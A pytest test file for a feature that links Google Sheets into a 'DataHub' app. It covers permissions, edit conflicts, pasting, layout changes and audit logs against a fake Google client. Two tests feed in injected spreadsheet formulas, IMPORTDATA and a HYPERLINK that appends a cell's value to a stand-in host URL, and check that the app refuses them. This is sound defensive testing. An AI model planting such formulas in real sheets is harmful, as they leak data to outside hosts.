"""Linked Google Sheets: Google holds the master copy, DataHub a copy that can be edited safely by several people."""
import threading

import pytest

from app import sheetlink
from app.db import SessionLocal
from app.models import SheetLink
from tests.conftest import client_for

URL = "https://docs.google.com/spreadsheets/d/1AbCdEfGhIjKlMnOpQrStUvWxYz0123456789/edit#gid=0"
URL2 = "https://docs.google.com/spreadsheets/d/1ZyXwVuTsRqPoNmLkJiHgFeDcBa9876543210/edit"


class FakeGoogle:
    """Stands in for Google: one spreadsheet per id, shared by every client, like the real thing."""
    books: dict = {}
    calls: list = []

    def __init__(self, sheet_id):
        if sheet_id not in self.books:
            raise sheetlink.SheetError("DataHub may not open this sheet. Share it with robot@example.com as an Editor.")
        self.book = self.books[sheet_id]

    def read(self, looks=False):
        return self.book["title"], [{"title": name, "rows": [list(r) for r in rows],
                                     "formulas": [[r, c, str(v)] for r, row in enumerate(rows) for c, v in enumerate(row) if str(v).startswith("=")],
                                     **({"color": self.book["colors"][name]} if name in self.book.get("colors", {}) else {})}
                                    for name, rows in self.book["tabs"].items()]

    def cell(self, tab, row, col):
        rows = self.book["tabs"][tab]
        v = rows[row][col] if row < len(rows) and col < len(rows[row]) else ""
        return str(v), str(v).startswith("=")

    def set_cell(self, tab, row, col, value):
        self.calls.append(("set", tab, row, col, value))
        self.book["tabs"][tab][row][col] = value

    def set_block(self, tab, row, col, values):
        rows = self.book["tabs"][tab]
        for i, line in enumerate(values):
            while len(rows) <= row + i:
                rows.append([])
            rows[row + i] += [""] * (col + len(line) - len(rows[row + i]))
            rows[row + i][col:col + len(line)] = [v.removeprefix("'") for v in line]

    def set_cells(self, tab, cells):
        for r, c, v in cells:
            self.set_block(tab, r, c, [[v]])

    def tabs(self):
        ids = self.book.setdefault("ids", {})
        for name in self.book["tabs"]:
            ids.setdefault(name, max(ids.values(), default=0) + 1)
        return {name: ids[name] for name in self.book["tabs"]}

    def raw(self):
        def value(v):
            return None if v == "" else {"formulaValue": v} if str(v).startswith("=") else {"stringValue": str(v)}
        return {t: {"id": i, "size": [1000, 26], "rows": [[value(v) for v in r] for r in rows]}
                for i, (t, rows) in enumerate(self.book["tabs"].items())}

    def put_back(self, tab, rows):
        self.book["tabs"][tab] = [["" if v is None else next(iter(v.values())) for v in r] for r in rows]

    def change_layout(self, *requests):
        for request in requests:
            self._change(request)

    def _change(self, request):
        (kind, r), = request.items()
        if kind in ("repeatCell", "updateBorders", "mergeCells", "unmergeCells", "sortRange", "setDataValidation",
                    "deleteDuplicates", "textToColumns", "updateDimensionProperties", "autoResizeDimensions", "addConditionalFormatRule", "deleteConditionalFormatRule") \
                or (kind == "updateSheetProperties" and r["fields"].startswith("gridProperties")):
            self.calls.append((kind, r))
            return
        tabs, ids = self.book["tabs"], self.tabs()
        named = {v: k for k, v in ids.items()}
        order = list(tabs)
        if kind == "addSheet":
            tabs[r["properties"]["title"]] = []
        elif kind == "deleteSheet":
            del tabs[named[r["sheetId"]]], self.book["ids"][named[r["sheetId"]]]
        elif kind == "duplicateSheet":
            tabs[r["newSheetName"]] = [list(x) for x in tabs[named[r["sourceSheetId"]]]]
        elif kind == "updateSheetProperties":
            p, name = r["properties"], named[r["properties"]["sheetId"]]
            if r["fields"] == "title":
                self.book["tabs"] = {p["title"] if k == name else k: v for k, v in tabs.items()}
                self.book["ids"][p["title"]] = self.book["ids"].pop(name)
            elif r["fields"] == "tabColorStyle":
                rgb = p.get("tabColorStyle", {}).get("rgbColor")
                self.book.setdefault("colors", {})[name] = "#" + "".join(f"{round(rgb[k] * 255):02x}" for k in ("red", "green", "blue"))
            elif r["fields"] == "index":
                at = p["index"] - (p["index"] > order.index(name))
                order.remove(name)
                order.insert(at, name)
                self.book["tabs"] = {k: tabs[k] for k in order}
        else:
            span = r.get("range") or r["source"]
            rows, a, b = tabs[named[span["sheetId"]]], span["startIndex"], span["endIndex"]
            by_rows = span["dimension"] == "ROWS"
            lines = rows if by_rows else [list(c) for c in zip(*rows)]
            if kind == "insertDimension":
                lines[a:a] = [[""] * len(lines[0]) for _ in range(b - a)]
            elif kind == "deleteDimension":
                del lines[a:b]
            else:
                moved, to = lines[a:b], r["destinationIndex"]
                del lines[a:b]
                at = to - (len(moved) if to > a else 0)
                lines[at:at] = moved
            rows[:] = lines if by_rows else [list(c) for c in zip(*lines)]

    def append(self, tab, values):
        self.book["tabs"][tab].append(list(values))


@pytest.fixture
def google(monkeypatch):
    FakeGoogle.calls = []
    FakeGoogle.books = {
        "1AbCdEfGhIjKlMnOpQrStUvWxYz0123456789": {"title": "Site contacts", "tabs": {
            "People": [["Name", "Company", "Email", "City"], ["Ada Lovelace", "Engines Ltd", "ada@engines.example", "London"],
                       ["Ben Ode", "Quay Co", "ben@quay.example", "Porto"]],
            "Totals": [["Item", "Amount"], ["Rope", "40"], ["Sum", "=SUM(B2:B2)"]]}}}
    monkeypatch.setattr(sheetlink, "make_client", FakeGoogle)
    return FakeGoogle.books["1AbCdEfGhIjKlMnOpQrStUvWxYz0123456789"]


def link(w, client=None, url=URL):
    return (client or w.emp).post(f"/api/projects/{w.p1}/sheets", json={"url": url})


def edit(client, fid, row, col, expected, value, tab="People"):
    return client.post(f"/api/files/{fid}/sheet/cells", json={"tab": tab, "row": row, "col": col, "expected": expected, "value": value})


def test_linking_and_who_may(w, google):
    assert link(w, w.emp2).status_code == 403                                  # adding to a project needs Upload access
    assert link(w, url="https://example.com/x").status_code == 400
    assert "Share it with" in link(w, url=URL2).json()["detail"]               # Google's refusal is passed on in plain words
    r = link(w)
    assert r.status_code == 201, r.text
    f = r.json()
    assert f["name"] == "Site contacts.xlsx" and f["linked"] is True and f["file_type"] == "spreadsheet"
    assert link(w).status_code == 409                                          # the same sheet twice in one project
    fid = f["id"]
    assert w.outsider.get(f"/api/files/{fid}/sheet").status_code == 404
    sheet = w.emp2.get(f"/api/files/{fid}/sheet").json()
    assert [t["title"] for t in sheet["tabs"]] == ["People", "Totals"] and sheet["can_edit"] is True
    assert sheet["tabs"][1]["formulas"] == [[2, 1, "=SUM(B2:B2)"]]
    assert w.emp.post(f"/api/files/{fid}/versions", files={"file": ("x.xlsx", b"x")}).status_code == 409
    # the usual features run on the copy
    assert w.emp.get("/api/files?q=lovelace").json()["total"] == 1             # search inside
    assert [c["name"] for c in w.emp.get("/api/contacts").json()["items"]] == ["Ada Lovelace", "Ben Ode"]
    assert w.emp.get(f"/api/files/{fid}/preview").json()["kind"] == "table"
    assert "Google Sheet linked" in [i["action"] for i in w.admin.get("/api/audit").json()["items"]]


def test_an_edit_goes_to_google_first(w, google):
    fid = link(w).json()["id"]
    r = edit(w.emp2, fid, 2, 3, "Porto", "Braga")                              # View access may edit a linked sheet
    assert r.status_code == 200 and r.json()["value"] == "Braga"
    assert google["tabs"]["People"][2][3] == "Braga"                           # Google has it
    assert w.emp.get(f"/api/files/{fid}/sheet").json()["tabs"][0]["rows"][2][3] == "Braga"   # and so does the copy
    log = [i for i in w.admin.get("/api/audit").json()["items"] if i["action"] == "Sheet cell edited"]
    assert log[0]["user"] == "Emp2" and "People!D3: “Porto” → “Braga”" in log[0]["detail"]
    assert edit(w.outsider, fid, 2, 3, "Braga", "x").status_code == 404
    assert edit(w.emp, fid, 1, 0, "Ada Lovelace", "=1+1").status_code == 400   # no formulas from DataHub
    r = edit(w.emp, fid, 2, 1, "=SUM(B2:B2)", "5", tab="Totals")               # and formula cells are protected
    assert r.status_code == 409 and r.json()["detail"]["kind"] == "formula"
    assert google["tabs"]["Totals"][2][1] == "=SUM(B2:B2)"
    assert edit(w.emp, fid, 99, 0, "", "x").status_code == 409                 # outside the sheet as it is now


def test_two_people_on_the_same_cell(w, google):
    fid = link(w).json()["id"]
    # Both looked at "London". The first save wins; the second is told, and nothing is overwritten.
    assert edit(w.emp, fid, 1, 3, "London", "Leeds").status_code == 200
    late = edit(w.pm, fid, 1, 3, "London", "York")
    assert late.status_code == 409 and late.json()["detail"] == {
        "kind": "changed", "current": "Leeds", "message": "Someone changed this cell while you were editing it."}
    assert google["tabs"]["People"][1][3] == "Leeds"
    # Having seen the new value, the second person can go ahead.
    assert edit(w.pm, fid, 1, 3, "Leeds", "York").status_code == 200
    # Different cells never get in each other's way.
    assert edit(w.emp, fid, 1, 1, "Engines Ltd", "Engines plc").status_code == 200
    assert edit(w.pm, fid, 2, 1, "Quay Co", "Quay & Co").status_code == 200
    assert [r[1] for r in google["tabs"]["People"][1:]] == ["Engines plc", "Quay & Co"]


def test_a_change_made_in_google_is_respected(w, google):
    fid = link(w).json()["id"]
    google["tabs"]["People"][2][3] = "Faro"                                    # someone edits in Google itself
    r = edit(w.emp, fid, 2, 3, "Porto", "Braga")                               # DataHub's copy still says Porto
    assert r.status_code == 409 and r.json()["detail"]["current"] == "Faro"
    assert google["tabs"]["People"][2][3] == "Faro"
    assert w.emp.get(f"/api/files/{fid}/sheet").json()["tabs"][0]["rows"][2][3] == "Faro"    # the copy caught up
    # a refresh brings in everything else that changed
    google["tabs"]["People"].append(["Cy Young", "Hill Co", "cy@hill.example", "York"])
    before = w.emp.get(f"/api/files/{fid}/sheet").json()["rev"]
    after = w.emp.post(f"/api/files/{fid}/sheet/refresh").json()
    assert after["rev"] == before + 1 and after["tabs"][0]["rows"][3][0] == "Cy Young"
    assert w.emp.post(f"/api/files/{fid}/sheet/refresh").json()["rev"] == after["rev"]       # nothing new: no change


def test_many_edits_at_the_same_moment(w, google):
    """Ten requests for the same cell at once: exactly one is accepted, the rest are told, none hangs."""
    fid = link(w).json()["id"]
    results, clients = [], [client_for("emp@example.com") for _ in range(10)]

    def go(i):
        results.append(edit(clients[i], fid, 1, 3, "London", f"City {i}").status_code)

    threads = [threading.Thread(target=go, args=(i,)) for i in range(10)]
    [t.start() for t in threads]
    [t.join(timeout=30) for t in threads]
    assert not any(t.is_alive() for t in threads)                              # nothing is stuck
    assert sorted(results) == [200] + [409] * 9
    assert len([c for c in FakeGoogle.calls if c[0] == "set"]) == 1            # Google was written exactly once


def test_rows_can_be_added_and_checks_follow(w, google):
    fid = link(w).json()["id"]
    r = w.emp2.post(f"/api/files/{fid}/sheet/rows", json={"tab": "People", "values": ["Dee Dee", "New Co", "dee@new.example", "Leeds"]})
    assert r.status_code == 201 and r.json()["tabs"][0]["rows"][-1][0] == "Dee Dee"
    assert google["tabs"]["People"][-1][2] == "dee@new.example"
    assert w.emp.post(f"/api/files/{fid}/sheet/rows", json={"tab": "People", "values": ["", ""]}).status_code == 400
    assert w.emp.post(f"/api/files/{fid}/sheet/rows", json={"tab": "People", "values": ["=A1"]}).status_code == 400
    # The checks run again on the changed copy (straight away here; after a pause in edits on the site).
    assert "Dee Dee" not in [c["name"] for c in w.emp.get("/api/contacts").json()["items"]]
    assert sheetlink.process_due(fid, at_once=True) is True
    assert "Dee Dee" in [c["name"] for c in w.emp.get("/api/contacts").json()["items"]]
    assert w.emp.get("/api/files?q=dee").json()["total"] == 1
    assert sheetlink.process_due(fid, at_once=True) is False                   # nothing changed since


def test_background_refresh_and_duplicates(w, google):
    fid = link(w).json()["id"]
    # an uploaded file that repeats rows of the sheet: flagged against the linked sheet's copy
    csv = b"Name,Company,Email,City\nAda Lovelace,Engines Ltd,ada@engines.example,London\nZed Zed,Z Co,zed@z.example,Rome\n"
    up = w.upload(w.emp, name="people.csv", content=csv).json()["id"]
    finding = next(d for d in w.pm.get("/api/duplicates").json() if d["kind"] == "row_overlap")
    assert {finding["file"]["id"], finding["other"]["id"]} == {fid, up}
    # a person answers "keep both"; the sheet then changes in Google and is checked again
    assert w.pm.post(f"/api/duplicates/{finding['id']}/keep").status_code == 200
    google["tabs"]["People"].append(["Zed Zed", "Z Co", "zed@z.example", "Rome"])
    with SessionLocal() as db:                                                  # make the copy look old
        db.get(SheetLink, fid).synced_at = None
        db.commit()
    sheetlink.sync_all(at_once=True)
    assert w.emp.get(f"/api/files/{fid}/sheet").json()["tabs"][0]["rows"][-1][0] == "Zed Zed"
    open_now = [d for d in w.pm.get("/api/duplicates").json() if d["file"]["id"] == fid]
    assert "row_overlap" not in [d["kind"] for d in open_now]                  # the answered finding is not raised again
    # in the trash, the sheet is left alone
    assert w.emp.delete(f"/api/files/{fid}").status_code == 200
    assert w.emp.get(f"/api/files/{fid}/sheet").status_code == 404


def paste(client, fid, row, col, values, expected, tab="People"):
    return client.post(f"/api/files/{fid}/sheet/paste", json={"tab": tab, "row": row, "col": col, "values": values, "expected": expected})


def test_pasting_a_block_is_all_or_nothing(w, google):
    fid = link(w).json()["id"]
    # past the last row is fine; a formula-looking or zero-led value is kept as the text it was
    d = paste(w.emp, fid, 3, 0, [["Cy", "=1+1"], ["Di", "0098"]], [["", ""], ["", ""]])
    assert d.status_code == 200, d.text
    assert google["tabs"]["People"][3][:2] == ["Cy", "=1+1"] and google["tabs"]["People"][4][1] == "0098"
    before = [list(r) for r in google["tabs"]["People"]]
    assert paste(w.emp, fid, 1, 0, [["X"], ["Y"]], [["Ada Lovelace"], ["someone else"]]).status_code == 409
    assert paste(w.emp, fid, 1, 0, [["1", "2"]], [["", ""]], tab="Totals").status_code == 409
    assert paste(w.emp, fid, 2, 1, [["9"]], [["=SUM(B2:B2)"]], tab="Totals").status_code == 409   # a formula cell
    assert google["tabs"]["People"] == before
    assert paste(w.outsider, fid, 1, 0, [["X"]], [["Ada Lovelace"]]).status_code == 404


def test_only_administrators_are_given_the_google_address(w, google):
    fid = link(w).json()["id"]
    assert w.emp.get(f"/api/files/{fid}/sheet").json()["url"] == ""
    assert w.admin.get(f"/api/files/{fid}/sheet").json()["url"].startswith("https://docs.google.com/")


def test_pasted_values():
    p = sheetlink.pasted_value
    assert p("=A1") == "'=A1" and p("+91 98765 43210") == "'+91 98765 43210" and p("007") == "'007"
    assert p("-5") == "-5" and p("1,23,000") == "1,23,000" and p("0") == "0"


def change(client, fid, cells, tab="People"):
    return client.post(f"/api/files/{fid}/sheet/edit", json={"tab": tab, "cells": [
        {"row": r, "col": c, "expected": e, "value": v} for r, c, e, v in cells]})


def test_editing_separate_cells_is_all_or_nothing(w, google):
    fid = link(w).json()["id"]
    d = change(w.emp, fid, [(1, 1, "Engines Ltd", "0098"), (4, 0, "", "Cy")])
    assert d.status_code == 200, d.text
    assert google["tabs"]["People"][1][1] == "0098" and google["tabs"]["People"][4][0] == "Cy"
    before = [list(r) for r in google["tabs"]["People"]]
    assert change(w.emp, fid, [(1, 0, "Ada Lovelace", "X"), (2, 0, "stale", "Y")]).status_code == 409
    assert change(w.emp, fid, [(1, 0, "Ada Lovelace", '=IMPORTDATA("http://x.example")')]).status_code == 400
    assert change(w.emp, fid, [(2, 1, "40", "9")], tab="Totals").status_code == 409   # it holds a formula, not 40
    assert google["tabs"]["People"] == before
    assert change(w.outsider, fid, [(1, 0, "Ada Lovelace", "X")]).status_code == 404


def layout(client, fid, op, **body):
    rev = client.get(f"/api/files/{fid}/sheet").json().get("rev", 0)
    return client.post(f"/api/files/{fid}/sheet/layout", json={"op": op, "rev": rev, "tab": "People", **body})


def test_rows_columns_and_tabs(w, google):
    fid = link(w).json()["id"]
    names = lambda: [r[0] for r in google["tabs"]["People"]]
    assert layout(w.admin, fid, "insert_rows", index=1, count=2).status_code == 200
    assert names() == ["Name", "", "", "Ada Lovelace", "Ben Ode"]
    assert layout(w.admin, fid, "delete_rows", index=1, count=2).status_code == 200
    assert layout(w.admin, fid, "move_rows", index=2, to=1).status_code == 200
    assert names() == ["Name", "Ben Ode", "Ada Lovelace"]
    assert layout(w.admin, fid, "move_rows", index=1, to=3).status_code == 200
    assert names() == ["Name", "Ada Lovelace", "Ben Ode"]
    assert layout(w.admin, fid, "delete_cols", index=3).status_code == 200
    assert google["tabs"]["People"][0] == ["Name", "Company", "Email"]
    assert layout(w.admin, fid, "rename_tab", name="Contacts").status_code == 200
    assert layout(w.admin, fid, "add_tab", name="contacts").status_code == 409      # the name is taken
    assert layout(w.admin, fid, "add_tab", name="New").status_code == 200
    assert layout(w.admin, fid, "copy_tab", tab="Contacts", name="Spare").status_code == 200
    assert layout(w.admin, fid, "move_tab", tab="Spare", index=0).status_code == 200
    assert list(google["tabs"]) == ["Spare", "Contacts", "Totals", "New"]
    assert layout(w.admin, fid, "color_tab", tab="New", color="#ff0000").status_code == 200
    assert next(t for t in w.admin.get(f"/api/files/{fid}/sheet").json()["tabs"] if t["title"] == "New")["color"] == "#ff0000"
    assert layout(w.admin, fid, "delete_tab", tab="New").status_code == 200
    assert "New" not in google["tabs"]
    assert "Sheet layout changed" in str(w.admin.get("/api/audit").json())


def test_layout_is_refused_for_view_only_and_when_the_sheet_moved_on(w, google):
    fid = link(w).json()["id"]
    before = [list(r) for r in google["tabs"]["People"]]
    for client, code in ((w.emp2, 403), (w.outsider, 404)):
        assert layout(client, fid, "delete_rows", index=1).status_code == code
    seen = w.admin.get(f"/api/files/{fid}/sheet").json()["rev"]
    google["tabs"]["People"][2][0] = "Changed in Google"
    r = w.admin.post(f"/api/files/{fid}/sheet/layout", json={"op": "delete_rows", "rev": seen, "tab": "People", "index": 1})
    assert r.status_code == 409 and len(google["tabs"]["People"]) == len(before)


def test_formulas_are_entered_and_edited(w, google):
    fid = link(w).json()["id"]
    assert change(w.emp, fid, [(3, 0, "", "=SUM(B2:B2)")], tab="Totals").status_code == 200
    assert change(w.emp, fid, [(2, 1, "=SUM(B2:B2)", "=B2*2")], tab="Totals").status_code == 200
    assert google["tabs"]["Totals"][2][1] == "=B2*2" and google["tabs"]["Totals"][3][0] == "=SUM(B2:B2)"
    assert change(w.emp, fid, [(2, 1, "=B2*2", "41")], tab="Totals").status_code == 200   # a plain value replaces it
    r = change(w.emp, fid, [(1, 0, "Ada Lovelace", '=HYPERLINK("http://x.example?d="&A2,"go")')])
    assert r.status_code == 400 and "HYPERLINK" in r.json()["detail"]
    assert "Refused: formula" in str(w.admin.get("/api/audit").json())
